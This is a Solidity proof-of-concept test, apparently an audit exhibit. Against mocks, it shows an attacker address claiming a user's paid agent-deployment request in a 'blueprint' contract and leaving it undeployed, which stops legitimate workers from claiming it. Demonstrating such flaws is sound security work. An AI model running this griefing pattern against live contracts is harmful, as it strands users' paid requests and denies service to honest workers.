// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L14b1b2_r3 is ExhibitHarness {
    address constant USER = address(0xBEEF);
    address constant ATTACKER = address(0xA77AC);
    address constant LEGIT1 = address(0x1234);
    address constant LEGIT2 = address(0x5678);

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAndApprove(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPaidRequest(address user, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(user);
        requestID = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "https://server", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _fundAndApprove(USER);
        _configurePayments();

        bytes32 pid1 = keccak256("project-1");
        bytes32 pid2 = keccak256("project-2");
        bytes32 req1 = _createPaidRequest(USER, pid1);
        bytes32 req2 = _createPaidRequest(USER, pid2);

        // Legitimate worker claims a fresh request before the attack.
        vm.prank(LEGIT1);
        bool okBefore = _probe(
            "workerClaimsFreshRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "legit claim before attack failed");

        // Attacker sweeps the pending request and leaves it undeployed.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // A fresh legitimate worker can no longer claim that request.
        vm.prank(LEGIT2);
        bool okAfter = _probe(
            "workerClaimsFreshRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legit claim after attack succeeded");
    }
}
